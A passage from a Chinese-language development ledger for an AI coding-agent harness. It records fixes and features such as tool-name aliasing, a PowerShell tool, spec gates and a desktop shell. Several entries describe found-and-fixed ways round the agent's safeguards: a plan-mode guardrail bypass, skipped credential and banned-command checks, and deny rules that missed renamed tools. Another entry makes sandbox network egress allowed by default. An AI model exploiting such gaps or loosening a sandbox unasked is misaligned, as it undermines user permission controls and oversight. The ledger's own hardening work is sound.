| `U-80` | **远程 host 就绪可被挂起 /health 拖过 10s 截止**（GitHub #121：fetch 无单次超时） | P1 | 小 | ✅ 2026-12-08（根因：默认等就绪只查 Date.now，单次 fetch 无 abort。修法：每次探测 AbortSignal，超时 min(1s,剩余预算)；总预算默认 10s；失败 SIGKILL 隧道。判据：挂起 /health 300ms 内失败并 SIGKILL；/health 过但 /auth 挂起也在同预算内失败并 SIGKILL；非 2xx 响应体 cancel；desktop 141/141；`spec/web-desktop-shell.md` AC-46；`postmortem/0057`） |
| `U-81` | **并发 /chat 绕过 maxConcurrentRuns**（GitHub #120：先数 running 后 runs.start，双请求超限） | P1 | 小 | ✅ 2026-12-08（根因：准入检查与登记非原子。修法：createRunAdmission 同步 running+reserved 判定/占位；读 body 前 acquire，runs.start 后释放预留，早退/异常 finally 释放。判据：两请求同时到达上限1 恰好一 200 一 429；400 早退释放槽；server 697/697；`spec/web-concurrency.md`；`postmortem/0058`） |
| `U-82` | **policy check 忽略 settings 的 permission.rules**（GitHub #119：真实会话拒、预检放行） | P1 | 小 | ✅ 2026-12-08（根因：预检没读设置/没传 rules。修法：globalSettingsFile+loadSettingsForProject，解析 rules/readRoots/readOnlyPrograms 传 createPolicy；只读不建目录。判据：直接调用+真 CLI XDG 隔离 deny rule 必拒；CLI 1934/1934；`spec/policy-history.md`；`postmortem/0059`） |
| `U-83` | **并发 queue add 写坏会话日志（重复 seq）**（GitHub #118：多进程各自 restore→append） | P1 | 小 | ✅ 2026-12-08（根因：只做 liveWriterPid 预检，无跨进程互斥。修法：新增 withEventLogWriteLock（fileLock→logLock）与 appendEventLocked，全部直写点统一锁内取号；queue/服务端写路由共用 file-lock，Runner 仅 claim writer 时持它；ls 走 queue-view replayFile。判据：8 add/8 ls/CLI↔serve/chat↔queue/启动窗口/残行只读/取号与锁序重入/team×queue；全量 8442 项（3 个并行抖动单跑 101/101 绿）；`spec/input-queue.md`；`postmortem/0060`） |
| `U-84` | **auth/memory selector 冲突静默选 global**（GitHub #117：--global+--project；未知 flag 回落 cwd） | P1 | 小 | ✅ 2026-12-11（根因：两入口各自先判 --global、未识别参数忽略。修法：共享 parseAuthorizationTarget，selector 至多一个、支持 =value、冲突/重复/缺值/未知参数 42、project trim；四条入口 shared parser；show 按所选项目读 store；maintain 错误路径不写；判据 direct+真 CLI；CLI 1946/1946；`spec/authorization.md`；`postmortem/0061`） |
| `U-85` | **auth/memory ls 拒绝帮助已声明的作用域参数**（GitHub #115：ls --project 稳定 42） | P1 | 小 | ✅ 2026-12-11（根因：ls 分支直接拒绝额外参数。修法：两条 ls 接共享 selector，显式时只渲染所选对象；缺省聚合不变；判据 direct scoped；CLI 1948/1948；`spec/authorization.md`；`postmortem/0062`） |
| `U-86` | **protocol stream send 失败泄漏在飞请求与块队列**（GitHub #110：迟到响应命中残留回调） | P1 | 小 | ✅ 2026-12-11（根因：set 后 await send reject 无清理。修法：捕获待办对象，send 失败仅删同一项并 abort 头部/队列；pendingCount 诊断；判据：失败后归零、迟到帧忽略、后续请求成功、并发双请求只清自己；protocol 41/41；`spec/framed-transport-history.md`；`postmortem/0063`） |
| `U-87` | **protocol fromBase64 宽松解码静默截断**（GitHub #111：非法字符/错 padding/非规范长度） | P1 | 小 | ✅ 2026-12-11（根因：Node Buffer.from 宽松 + decode 只查字符串。修法：结构正则 + 解码重编码逐字一致；body/data 入口校验。判据：非法集合/合法集合/空载荷；protocol 43/43；`spec/framed-transport-history.md`；`postmortem/0064`） |
| `U-88` | **channel 处理失败仍被去重吞掉，平台重投无法重试**（GitHub #112：绑定/run/send 失败后 duplicate） | P1 | 小 | ✅ 2026-12-11（根因：dispatch 一开始永久 seen。修法：DedupeWindow.forget；仅成功后保留，任一失败撤销。判据：绑定写/run 失败重投重跑，send 失败只重发缓存回复、不重跑 run，成功后再 duplicate；空 id 不进出重发缓存；channel 7/7；`spec/channel.md`；`postmortem/0065`） |
| `U-89` | **cosmokit clone 丢失 TypedArray/DataView 类型与视图语义**（GitHub #113：全部降级成 ArrayBuffer） | P1 | 小 | ✅ 2026-12-11（根因：view 只 slice byteLength。修法：克隆完整 backing buffer，按原构造器/offset/length 重建；DataView/Buffer/SAB 特判。判据：Uint8/Int16/Float64/Clamped/BigInt/DataView/Buffer/SAB；5/5；`packages/cosmokit/README.md`；`postmortem/0066`） |
| `U-90` | **daluo tools --json 被渠道长连接句柄拖住不退出**（GitHub #114：输出完成进程仍挂 15s+） | P1 | 小 | ✅ 2026-12-11（根因：一次性命令只 return，第三方插件遗留 interval/socket 决定寿命。修法：flush 后显式退；手动 beforeExit 保延迟日志。判据：遗留 interval 插件 10s 内退出、1600 工具大 JSON 完整、beforeExit 异步日志仍在；CLI 1950/1950；`spec/tool-registry-history.md`；`postmortem/0067`） |
| `U-91` | **检查工作流随公开仓恢复 push/PR 触发**（私有仓计费阻断已消失） | P1 | 小 | ✅ 2026-12-14（`.github/workflows/check.yml`：`npm ci → npm run build → npm run check`；push main/master + PR + 手动；与 pre-commit 同一条 check 链。判据：本地完整链 9782 passed / 7 skipped、0 failed；历史与恢复条件见 `spec/tech-stack.md`「CI（工作流）」2026-12-14 补记） |
| `U-92` | **`TODO.md` 纳入 tracked 体积预算**（活账本此前无界） | P2 | 小 | ✅ 2026-12-14（`scripts/tracked-budget.json` 新增 `TODO.md` 分项 448 KiB，实测 406 KiB；超线只能归档旧条目，只降不升。判据：`npm run check:tracked-budget` 绿；口径见 `spec/tracked-budget-scope.md` 2026-12-14 补记） |
| `U-93` | **两条负载敏感用例稳定化**（`mods-hot-reload` 的 `fs.watch` 等待 3s→8s；`task-wait` 改用 READY 文件放行） | P2 | 小 | ✅ 2026-12-14（热重载：`等到` 缺省 8s，判据仍是「最终生效」；task-wait：后台命令等 `READY` 文件，不再与调度耗时赛跑。验证：两个文件各连跑 3 次全绿；修后完整 `npm run check` 9782 passed / 7 skipped） |
| `U-94` | **仓库主入口迁到公开 `AZSs/daluo-open`**（origin + npm 包元数据 + 文档口径） | P1 | 小 | ✅ 2026-12-14（`git remote -v` 指向公开仓；`packages/cli` / `packages/core` 的 repository/homepage/bugs 同步；`spec/web-desktop-shell.md` 的「源码私有」口径修正。**未决**：公开仓 `main` 是 2026-12-11 单提交快照，与本地 `master` 的 2,107 个提交无共同祖先，首次推送策略需单独决定） |

### `C-01` 代码整理：`nodeGrep` 兜底抽独立文件 ⬜ 待定（2026-11-30）

**性质**：**可选整理，不是必须的拆分**。`packages/core/src/agent/tools/grep-glob.ts`（1132 行）职责单一、结构健康，
**不违反「按职责拆、不按行数拆」（见 `CLAUDE.md` 代码组织节）**。唯一可做的是把内置纯 Node 兜底实现
`nodeGrep`（约 L278~512，235 行）从「rg 主路径 + 工具契约」中**物理分离**，让「rg 子进程主路径」与
「rg 缺席时的 Node 遍历兜底」两个实现各归其位，与文件头「rg 缺席时走内置纯 Node 遍历兜底」对应。

**为什么只是「可选」**：`nodeGrep` 是 rg 缺席时的完整线性兜底（walk → 读 → 正则匹配 → 上下文裁剪 → 组装），
无重复、无第二套职责、无上帝函数。抽出去收益是「实现分层更清晰」，代价是「一个跨文件内部调用」。
按职责判据它现在**不该为拆而拆**，故标 P3、待定，不做不违反任何约束。

**若做，动作**：抽 `nodeGrep`（及其依赖的 `walkFiles`/`escapeRe` 等纯兜底 helper）到
`packages/core/src/agent/tools/grep-fallback.ts`，`grep-glob.ts` 只保留 rg 主路径 + 两个工具契约；
注意体积棘轮（`spec/source-budget.md`，红线 2000）：新文件不超线即可，原文件涨不涨都如实入账。

### `T-02` SendUserFile ✅ 已完成（2026-11-26）

**缺口**：模型产出报告/截图/表格后只能写一句「我放在 `out/report.md`」，用户得自己去文件树里扒。
CC 有 `SendUserFile`，本仓没有出口（`open_file` 是「顺便看一眼某处」，不是「这把活儿的产物拿走」）。

**落地**：新工具 `send_file`（`core/src/agent/tools/send-file.ts`），走**与 `open_file` 并列的第二条界面流**
（`界面交付流()`）：

- 结构化请求 `{ requestId, 会话, path, 相对路径, 大小, at }`；**不返回文件内容**；结果明确**不说「用户已收到」**
  （Web 的订阅是进程级常驻的，页面没连上时只是排队——第一轮审查抓的假声明）。
- 逐条 fail loud：工作区外 / 非普通文件 / 不存在 / 超限 / 没有任何宿主 UI（headless）。
- 上限 **16 MiB**，与 Web `/file/raw` 的 `MAX_RAW_BYTES` 对齐（设 25MB 会「交付成功但下载必 413」）。
- 界面：TUI 订阅后**直接开预览面**（不往消息区写回执）；Web `/live` 发 `{ui:{kind:'交付文件',path,rel,size}}`，
  预览栏加**下载**（`<a download>` → `/file/raw`）。**两条待发队列各排各的**，丢弃帧带 `uiDroppedKind`。

**判据**：`send-file.test.ts` **12 条** + `live-hub-ui-queue.test.ts` **4 条**（hub 级：两类各排各的 /
各自溢出带 kind / 取走即删 / 有订阅者直接广播且帧里真有 rel+size）+ `liveFrames.test.ts`（交付帧 + 丢弃带 kind）+
`downloadLink.test.ts` **3 条**（encode / basename / 空路径退回 `file`）+ `check:tools-table` 18 项。

**变异验证 8 处**：不做工作区检查 / 不查上限 / 没界面也说成功 / headless 也成功 / 两条队列改回一条 /
丢弃帧去掉 kind / 广播帧不发 size —— 逐个变红后还原。

**边界（如实记）**：①TUI 跨会话静默丢弃仍计为「已交付」（订阅方过滤，工具侧无从知道）；
②Web 连接队列满时 `broadcast` 仍返回 true（只计 `dropped`）；③交付后文件被改/删，预览面在二进制/图片/PDF
面不会主动提示（文本面有）；④plan 模式会放行 `send_file`（`readOnly: true`，与 `open_file` 同口径——语义待拍板）。

### `T-03` PowerShell 工具 ✅ 已完成（2026-11-26，判据注入平台 + **真 Windows 未验**）

**缺口**：`defaultShell()` 在 Windows 上返回 `bash.exe`，干净机器没有 Git Bash ⇒ `bash` 直接 ENOENT，
模型没有任何命令工具；而 bash 语义（`sleep` / `/dev/null` / 单引号）硬套 PowerShell 只会错。

**落地**：`core/src/agent/tools/powershell.ts` + `names.POWERSHELL` + `assembly` 条件注册 + `policy` 三档分支。

- **条件注册**：只在 **win32** 自动探测（`pwsh.exe` → `powershell.exe`）；非 win32 不自动启用
  （装没装 pwsh 不该改变工具面）；`DALUO_POWERSHELL` 是显式逃生口（任何平台都认，指了不存在 ⇒ 不注册）。
  没有 PowerShell ⇒ 工具不在表里（与 `web_search` 同一口径，表闸固定 env 也不会红）。
- **argv**：`-NoProfile -NonInteractive -Command <命令>`。
- **失败如实**：缺命令 / 找不到 PowerShell / 超时（带部分输出）/ 非零退出（带 stderr）/ 空输出明说。
- **policy**：`read-only` 拒 · `workspace` 逐次问 · `danger-full` 放行；**不做按段授权、不吃 prefix 规则**
  （PowerShell 的 `;`/对象管道/`$env:`/`&` 与 bash 不同，判定器一个都不能复用——判不准就不预先批准）。

**判据**：`powershell.test.ts` **25 条**（平台矩阵 3 / 执行与失败 6 / policy 三档 3 / 一轮审查 6 / 二轮审查 7）。
**变异验证 13 处**逐个变红后还原。

**第一轮 Claude Code 独立审查 2 个 P0 + 5 个 P1**：P0 = ①**执行目录不受策略控制**（工具没声明 `cwdScoped`，
模型自带的 `cwd` 反而生效 ⇒「判定在 A 目录、执行在 B 目录」）；②**plan 模式护栏被绕过**（PS 声明 `shell: true`
落进 bash 的 plan 处置，而那条在「有沙箱后端」时放行任意命令并把沙箱切只读——PS 不接沙箱）。
P1 = 超时不留孤儿（裸 `execFile` 只杀父进程）· 子进程环境未脱敏 · Guardian 不覆盖 PS ·
`-Command "<原文>"` 会被 Windows 命令行剥一层引号（改 `-EncodedCommand`）· PS 分支落在 bash 扫描之后（被误判）。
另修同族：控制台编码（中文 Windows 是 GBK）用 prelude 设 UTF-8。

**第二轮 1 个 P0 + 4 个 P1**：P0 = **全权档绕过了两条与语法无关的硬墙**（禁命令子串、凭据短名单）→
在 PS 分支里补上（凭据那条用新的 `疑似凭据文本()`：归一 `\`→`/` + 放宽边界，因为 `凭据类路径` 只认
「单个路径字符串」）。P1 = abort signal 没接（`Tool.run` 的第二参被丢）· Windows 上「超时收树」是空操作
（`process-group.ts` 没有 win32 分支 → 补 `taskkill /T`）· `check:tools-table` 在 Windows 上必红
（→ `assembleTools` 收 `platform`，闸钉 linux）· 「不吃 prefix 规则」与实现不符（如实改成
「用户显式写的 `tool:'powershell'`/`'*'` 规则仍会命中」）。

**边界（如实记）**：①**开发机是 macOS，没在真 Windows 上跑过**（平台/可执行文件/编码靠注入判据钉）；
②不支持 `run_in_background`（那是 bash 那条路的属性）；③控制台编码（GBK）未处理。

### `T-04` 工具名单字对齐 ✅ 已完成（2026-12-03）

**缺口**：参考 5 家（claudecode / codex / dsh / pi / opencode，**不含 Tianshu**）里，读/写用单字的有 4 家
（`Read`/`Write`、`read`/`write`），codex 没有独立读写工具（`exec_command` + `apply_patch`）；只有本仓是
`read_file`/`write_file`。跨 harness 的模型先验落在本仓就是「未注册工具」。

**落地**：
- `names.ts`：`READ_FILE = 'read'`、`WRITE_FILE = 'write'`——常量名不动，值与全部引用仍由单一来源驱动。
- 旧名兼容（**只读侧**，旧名不再注册）：`LEGACY_READ_FILE`/`LEGACY_WRITE_FILE` + `规范工具名()`，接进
  `permission.rules` 匹配、技能 `allowed-tools`、`DALUO_TOOL_GROUPS`、压缩「最近写过的文件」、完成门
  `collectCalls`、`session-files` 所有权、turn-changes、嵌套 `AGENTS.md` 注入。
  **为什么必须**：`write_file` 是会改文件的工具名——旧日志认不出它 ⇒ 完成门的独立验证静默失效；
  用户写的 `deny write_file` 旧规则认不出新名 ⇒ 直接绕过权限。
- 顺带修掉一处死映射：`mods/manager.ts` 的 `CC_TOOL_ALIASES` 早就键在小写 `read`/`write` 上，
  与实际工具名不符，这两条一直没命中；改名后 CC 兼容 mod 才真拿到 `Read`/`Write`。
- `Thread.tsx` 的显示表保留 `read_file`/`write_file` 旧键，历史会话仍显示「读取/写入」。

**判据**：`npm run typecheck` 0 错误；`npm run check:tools-table`（22 个工具与 `assembleTools` 逐行一致）；
`packages/core/test/agent/tools/tool-names.test.ts` 等改名相关用例全绿；旧名用例见下（权限规则/所有权/完成门）。

**对抗审查（2026-12-03，两路 claude-code 只读审查 + 逐条复核）**：抓到 **P0 一处**——外挂钩子
`matchesTool` 按裸名精确比，旧配置 `write_file` 的 PreToolUse 守卫改名后**静默失效**（安全面），已归一
（`hooks/external.ts`，带旧名用例）；**P1 一处**——agent 档 `tools` 写旧名会让 `narrowTools` 抛错、
服务端每个请求 400（`profile.ts` 解析期归一）。另修：4 处硬编码名集合改走 `names.ts` 常量
（`mutation-checkpoint`/`permission-rules`/`compaction`/`turn-changes`）、结构门与目录断言的字串边界
（`read` 是 `read_file` 的子串，旧断言会空转）、负向数组断言补旧名、`auth stats`/Web 汇总/`disallowed-tools`/
`subagent({tools})` 的旧名归一，并新增 `session-files` 旧名用例。
**经复核为误报**：`lessons.ts` 的 `需先 read` 正则本来就同时命中 `需先 read_file`（子串）。
**如实留档未修**：①其余 git 子进程仍未全部走 `gitSpawnEnv()`（钩子环境下的潜在认错仓库，非本次引入）；
②`multiedit` 的 `edits[]` 在 `mutationPaths`/turn-changes/compaction 里未被识别（改名之前就有的缺陷）；
③完成门 `collectCalls` 的旧名归一仍只有构造性保证、没有直接用例。

### `T-05` 工具名归一 ✅ 已完成（2026-12-03）

**缺口**：模型带别的 harness 的先验写 `Read`/`Bash`/`Task`/`TodoWrite`，本仓按精确名查表 ⇒「未注册工具」。
`T-04` 把本仓名字对齐了多数派，但**改不了模型的语言习惯**。

**落地**：
- `ToolRegistry.resolveName`（`agent/tool-registry.ts`）四层：精确名 → 本仓旧名（`规范工具名`）→
  跨 harness 别名（`agent/tool-aliases.ts`，键小写：`TodoWrite`→`todo_write`、`WebFetch`→`web_fetch`、
  `Task`/`Agent`→`subagent`、`KillShell`→`task_stop`…）→ 大小写不敏感且**恰好一个**可见工具命中。
- 归一在 `request-step` 构建 tool-call 块时做**一次**（派发与 policy 之前，单一入口）；规范名进
  `toolName`（下游按名比对），原始拼写写 `rawToolName`（`schema-assistant.ts` 新增可选字段，
  `spec/session-event.md` 同步）。同一套规则（`resolveToolName(raw, 可见名清单)`）也用于
  `subagent({tools})`、`workflow` 节点 `tools`、REPL 脚本 `tools.<name>`。
- 三条约束：**歧义不猜**（同层 `read` 与 `Read` 并存 ⇒ 放弃）、**restriction 不放行就不算**、
  **不做模糊匹配**（编辑距离会静默执行另一把工具）。**显式工具名单不回退全量**（全认不出 = 零工具）。

**对抗审查（2026-12-03，两路 claude-code + 逐条复核）**：

- **P1**：`permission.rules` 只做旧名映射 ⇒ 用户写的 `deny Write`/`deny Task`/`deny KillShell`
  在归一后的调用上**静默不命中**（deny 是自动放行前最后一道）。修：规则名与调用名**双向**归一
  （`同一个工具`）；外挂钩子 `matchesTool` 同步双向。
- **P1**：插件撞名守卫只比精确名 ⇒ 插件叫 `Read`/`read_file` 会被模型写的兼容拼写**精确命中**，
  正是守卫要防的「看起来像内置、实际是别的」。修：`mergeTools` 按**等价类**判冲突。
- **P2**：归一用 `list()`、派发用 `get()`；父层 restriction 对子层注册的工具两种口径。修：候选名逐个过 `get()`。
- **P2**：`subagent({tools})` 全认不出时回退成全量（最小权限反了）。修：显式名单不回退。
- **P2**：REPL / workflow 节点未接归一。修：接上。
- **P2**：`DALUO_TOOL_GROUPS` 与 agent 档 `tools` 也按同一套归一（原为响亮失败，但不该和别处不一致）。
- **边界（如实记）**：只归**名字**，不翻译**参数名**（cc 的 `file_path` vs 本仓 `path` 仍会参数校验失败，响亮）；
  MCP server 与 external-import **有意不归一**（对外协议面按 `tools/list` 精确匹配；历史导入按原样保留）。

**判据**：`tool-registry.test.ts` 9 条（精确优先于别名/大小写/旧名/别名/歧义/未知/restriction/与派发同口径）+
`tool-loop.test.ts` 2 条（正向：写 `Read` ⇒ 按 `read` 执行且 `rawToolName=Read`；反向：写规范名 ⇒
不带 `rawToolName`，均按 tool-call 块字段断言）+ `schema.test.ts` 1 条（可带 / 可省 / 空串拒）+
`subagent.test.ts` 3 条（`Read` 命中 / 全认不出 = 零 / 显式空名单 = 零）+
`workflow.test.ts` 1 条（节点 `tools` 写 `Read` 能解析）+ `repl-tool.test.ts` 2 条 +
`permission-rules.test.ts` 2 条（大小写 / CC 拼写 deny）+ `external-hooks.test.ts` 1 条（双向/不模糊）+
`plugin/tools.test.ts` 1 条（等价类撞名）。`npm run check` 全绿。

### `D-02` spec 验收场景改成 GWT ✅（2026-11-27）

参考 **wave-agent** 的 spec 体例（126 份里 **125 份**用「假设/当/则」，共 5312 条）。对比后决定**合并而不照搬**：
保留我们比它强的那条（AC → 测试标题的**机检引用**，他们的 `**独立测试**` 是散文、没有任何闸能回答「这条被验了吗」），
把形式换成 GWT。

**为什么这件事值钱（不是体例洁癖）**：一行式 AC 会把**前提省掉**，而这一轮挖出的严重缺陷**绝大多数生活在特定前提下**——

| 缺陷 | 它的前提 |
|---|---|
| `write` 把 GBK 写成 UTF-8（P0） | **文件是 GBK** |
| `edit` 在 CRLF 文件上产出混合行尾 | **文件是 CRLF** |
| `read` 在 cap 边界丢换行 | **那一行恰好等于上限** |
| `task_stop` 留孙进程 | **孙进程忽略 SIGTERM** |
| 钩子归因假阴性 | **钩子放在 `core.hooksPath`** |

写成 GWT 时那个前提**必须写出来** ⇒「想不到这个形态」在**写 spec 的那一刻**就暴露，不用等对抗审查。

**落地**：
- `scripts/check-spec-scenarios.ts` 加**第 4 条判据**：每条 `AC-n` 行必须同时含「假设」或「当」与「则」（只看首行）；
  自检样本也换成 GWT，并加一条坏样本（一行式 ⇒ 必须被抓）。
- `spec/spec-template.md`：模板改成 GWT，并补 `**独立测试**` 一行、`## 边界情况`、`## 非目标（明确排除）` 两节。
- **一次性改完 11 份受检 spec 的 75 条 AC**（不是「新的才要求」——那会留下两套体例）。

**红证（`规则必红过`）**：把 `spec/mods.md` 的 AC-1 改回一行式 ⇒
`✗ spec 验收场景不合规（1 处）` + 点名 `spec/mods.md:83 AC-1` + **真实 `EXIT=1`**；还原 ⇒ `EXIT=0`。
（第一次红证**没红**——我塞的样本后半句仍带「假设」和「则」；重塞真正的单句才红。这条本身也是教训：
**塞违规样本要真的塞干净**。）

**顺带修**：`gate-registry.ts` 里这份 spec 的夹具还是旧一行式 ⇒ G2 正控报「合法样本却拿到退出码 1」；已改成 GWT 形态。

### `D-01` spec 模板：用户故事 + 编号验收场景 ✅ 已完成（2026-11-26）

**缺口**：spec 的「判据」是散文——有几条、编号连不连续、**有几条真被测试钉住**，全靠人读。
写进 spec 但没测试引用的验收条件，读起来像验过了，实际是**假承诺**。

**落地**：`spec/spec-template.md`（模板 + 机检口径 + 边界）+ 新闸 `scripts/check-spec-scenarios.ts`
（`npm run check:spec-scenarios`，已进 `check` 链与 `scripts/gate-registry.ts` 的必红表）。

三道判定：①`## 用户故事` 至少 1 条「作为…我要…以便…」（容忍 markdown 粗体）；②`## 验收场景` 的
`AC-n` 从 1 **连续**不重复；③每条 `AC-n` 必须在 `packages/*/test/**` 里被 `[AC-n]` **字面量**引用。

**受检面是清单**（`必需场景的spec`，当前 1 份：`spec/repl-tool.md`）：267 份 spec 里大量是历史/调研/对照文档，
一刀切只会逼人写形式化空场景。约定「新设计 spec 自己加清单」——这条**做不到机检**，如实写进 spec 与评审面。

**判据**：闸单测 `packages/core/test/scripts/spec-scenarios-gate.test.ts` **18 条**（正控 / 缺故事节 / 散文故事 /
断号 / 重复 / 场景写在节外 / 无测试引用 / 自检与下限 / **逐项存在性** / **注释不算引用** / 标题行提取 /
**真跑三态 0·1·2**）。**第二轮 2 个 P1**：①**场景行格式偏一点就静默跳过**（`* AC-3：…` / `- **AC-3**：…` 不被收集 ⇒
AC-3 既不必连续也不必被引用）→ 节内「含 `AC-n` 但不达标」的行**直接判违规**（fail loud），
并放宽列表符与粗体；②**引用语料自污染**（扫全仓测试 ⇒ 另一份 spec 的测试也能满足它）→ 清单项绑自己的测试文件，
只在那几个文件里搜；③判据两份清单一并存 → 合并成 AC 一份。

**变异验证 4 处**：删编号连续性 / 去掉测试引用检查 / 自检恒真 / 清单存在性塌陷 ——
前三条由**单测**抓红；注册表的 G2 额外守「断号 ⇒ exit 1」。**订正**：第一版 TODO 说「G2 是自检恒真的护栏」，
**说反了**——G2 夹具始终铺出合法 spec，自检恒真它抓不到（那是单测的 `自检(() => [])` 抓的，见第一轮审查）。

**顺带**：`spec/repl-tool.md` 补齐「用户故事 + AC-1..AC-8」，测试标题打 `[AC-n]`；
**原来的 12 条散文判据已删掉**（与 AC 并存 = 两份清单必然漂，第二轮审查 P1-3）。
如实记：`[AC-n]` 是**存在性**引用，不等于「语义上真的覆盖了这条验收」（例如 AC-5 的 4 种档位组合，
测试只覆盖了「内层调用经过同一套 `tools/pre-execute`」这一层）——语义覆盖仍靠评审。

### `D-02` 桌面端壳（Electron，无端口载体）✅ 已完成（2026-11-27）

- **做了什么**：新增 `packages/desktop`。Electron 主进程把 `app://daluo/*` 重写成 `http://127.0.0.1/*`
  （显式补 loopback Host、删 Origin）交给 `createDaluoFetch`——**不 bind 端口**；宿主装配复用
  `@daluo/cli/serve` 的 `resolveServeRuntime` / `serveServerOptions`（web 与桌面同源，不复制接线）。
- **验证**：`packages/desktop/test/` 9 例（AC-1..AC-7 全有 `[AC-n]` 引用，`check:spec-scenarios` 通过）；
  `npm run desktop:smoke` 真起 Electron：`origin=app://daluo`、`#root` 已挂载、`/health` 200；
  `npm run desktop:pack` 产出 `大罗.app`，**打包态同一冒烟通过**。
- **边界**：首发仅 macOS arm64、unsigned（ad-hoc 签名）；签名/公证/自动更新/Windows 见
  `spec/web-desktop.md` §② 排低。前端三处 `EventSource` 零改动（探针实测 `app://` 下可用）。
- **spec**：`spec/web-desktop-shell.md`（accepted，含 AC-1..AC-7）。

### `D-03` 桌面独有项：原生目录选择器 / 启动页 / 图标 ✅ 已完成（2026-11-27）

- **原生目录选择器**：preload 用 `contextBridge` 只暴露 `pickDirectory()`；主进程 `dialog.showOpenDialog`
  先过发送方校验（主窗口 webContents + `app://daluo` 文档），选中后走已有 `POST /workspace` 切根。
  浏览器里没有桥，侧栏按钮不出现（Web 端零变化）。
- **启动页**：宿主装配期间显示 420×330 无边框卡片（`showInactive`、不抢焦点），主窗口
  `ready-to-show` 时关闭；宿主装配失败时把错误画在启动页上。
- **图标**：`.scratch/brand-mark/ref.png`（透明底）→ 1024 圆角白底 `icon.png` + `icon.icns`；
  dev 态设 Dock 图标，打包态覆盖 `Contents/Resources/electron.icns`。
- **验证**：`packages/desktop/test/picker.test.ts`（AC-9）、`packages/web/test/desktopBridge.test.ts`
  （AC-8）、`paths.test.ts`（AC-10）；`npm run desktop:smoke` 在 dev 与打包态都读到
  `桥=function`、`窗口数=1`；打包后 `plutil -p` 的 `CFBundleIconFile=electron.icns` 且文件已替换。
- **spec**：`spec/web-desktop-shell.md` 决策 7/8 + AC-8..AC-10；`spec/web-desktop.md` 目录选择器行已更新。

### `U-22` 皮肤设置分区整页白掉（渲染期未声明状态）✅ 已修（2026-11-27）

- **现象**：桌面端/Web 端点开「设置 → 皮肤」后界面整个消失，只剩插件挂在 body 上的壁纸。
- **根因**：皮肤插件客户端组件用了 `提示 / set提示`，状态未声明；渲染 `提示 === null` 抛
  `ReferenceError`，React 整棵树卸载（壁纸在 React 之外，所以还在）。引入提交 `67a21734`。
- **修法**：`packages/desktop` 无关——补 `useState`；新增 `packages/web/test/skinClient.test.ts`
  用假 React 真渲染该分区组件。红证：删掉状态声明 ⇒ 用例红、报错 `提示 is not defined`；还原后绿。
- **复盘**：`postmortem/0015-skin-client-undefined-state.md`（六段 + 时间线证据）。

### `U-20` 沙箱出网默认放行（`DALUO_SANDBOX_NETWORK=0` 关闭）✅ 已完成（2026-11-27）

- **做了什么**：新增 `packages/core/src/agent/tools/sandbox-network.ts` 的 `沙箱出网开(env)`：
  未设置 / `1` / `true` ⇒ 放行；`0` / `false` / `off` ⇒ 禁网（大小写、空白宽容）。
  `bash.ts` 改用它；`buildSandboxProfile` / `buildBwrapProfileArgs` / unshare 前缀的缺省翻成放行，
  显式 `allowNetwork:false` 才禁。只动网络默认真值，**不动文件边界**。
- **TDD（先红后绿）**：先写 `sandbox-network.test.ts` 跑红（模块不存在）→ 实现后 4/4 绿；
  `sandbox.test.ts` 的默认档、只读档、真机 curl、bwrap 判据全部按新语义改写。
- **真机**（`sandboxLaunch` seatbelt，非外层 shell）：默认 `curl registry.npmjs.org` ⇒ `200`；
  `nc -z 111.124.197.91 15006` ⇒ 成功；`DALUO_SANDBOX_NETWORK=0` ⇒ curl `000`、nc 连不上；
  两档 profile 的 `(deny file-write* (subpath "/Users"))` / 只读档 `deny file-write*` 都在。
- **spec**：`spec/sandbox.md` 演进节改为「默认放行，`=0` 关闭」并保留风险说明；
  `scripts/config-registry.ts` 缺省改为「放行（`=0` 关）」。

### `B-01` 产物 / 宿主边界闸 ✅ 已完成（2026-11-26）

**来源（有据）**：wave 的 `scripts/check-sdk-surface.mjs`——它那边的现场是「为复用两条文案而从桶入口 import ⇒
宿主把整个 SDK 图连坐进产物 ⇒ 平台包在求值期抛错 ⇒ 桌面端与插件装出来打不开」。

**落地**：`scripts/check-sdk-surface.ts`（`npm run check:sdk-surface`，已进 `check` 链与闸的必红表，
`MIN_注册表` 22 → 23）+ `spec/sdk-surface.md` 演进节。四项判定：

1. **导入面**：外壳包（`web` / `protocol`）只许用策展面，不许碰 `@daluo/core/internal`；
2. **策展面闭包**：从 `core/src/index.ts` 沿相对导入走完，裸导入只许 `node:*` 与白名单（cordis/cosmokit/zod）；
3. **可选能力包必须惰性**：lsp/terminal/team/memory/computer-use 不许出现在那个闭包里（要宿主注入）；
4. **声明**：可发布**库**包必须 `sideEffects:false` + `exports` 无通配且 `"."` 指向真实文件（应用包 `bin` 豁免）。

**实测**：闭包 **241 文件 / 18 个裸导入**全在白名单内；上线时抓到 1 个真缺口——**`@daluo/core` 缺
`sideEffects: false`**（已补）。

**第一轮审查 2 个 P0**：①**闭包不是真闭包**（行正则跨不过换行 ⇒ 多行 import / `await import()` / `require()`
全漏，实测两个子图不在闭包里）→ 改用编译器级 `extractFile`（读数 239/17 → **241/18**），抽取器进自检；
②**`sideEffects:false` 没进发布物**（源码写了、`dist/package.json` 没抄 ⇒ 宿主装到的那份仍摇不掉树）→
`发布manifestOf` 透传 + `verify-sdk` 断言。P1：`./a.js → a.ts` 映射 + 越界相对导入不跟、`MIN_CLOSURE_FILES` 200→230、
新增裸导入数下限、把名不副实的「删 sideEffects ⇒ 1」改成**真变异夹具**。

**第二轮 2 个 P1**：①越界相对导入原本**静默跳过**（= 同时绕过判定 1/2/3 的暗道）→ 记进 `越界` 并判违规，
外壳包跨包相对导入同样报红；②**入口守卫在 Windows 恒假**（按文件名后缀比 URL）→ 改 `pathToFileURL`，
否则该闸在 Windows 上假装通过。

**判据**：`sdk-surface-gate.test.ts` **16 条** + `build-sdk-manifest.test.ts` 2 条（含「注释掉的 import 不算」与「真跑真仓 ⇒ 0」）+ 闸注册表必红
（夹具 = 闭包里 `import 'lodash'` ⇒ exit 1）。**变异验证 7 处**：退回行正则 / 白名单加 `lodash` / 去掉可选包判定 / 外壳包判定反过来 /
去掉 `sideEffects` 检查 / 越界相对导入静默跳过 / 外壳包跨包相对导入不报 —— 逐个变红后还原。

**边界（如实记）**：①只判**依赖与入口的形状**，不判宿主真实产物体积（那要真打包）；②清单（`OPTIONAL_PACKAGES` /
`SHELL_PACKAGES`）在代码里，「哪一包算外壳」是判断，加包要同步改。

### `B-02` 五条架构原则 + `check:principles` 闸 ✅ 已完成（2026-12-04）

**来源**：用户给的「企业级架构设计原则」五条（Model/Harness 解耦、编排/Runtime 解耦、状态外置、
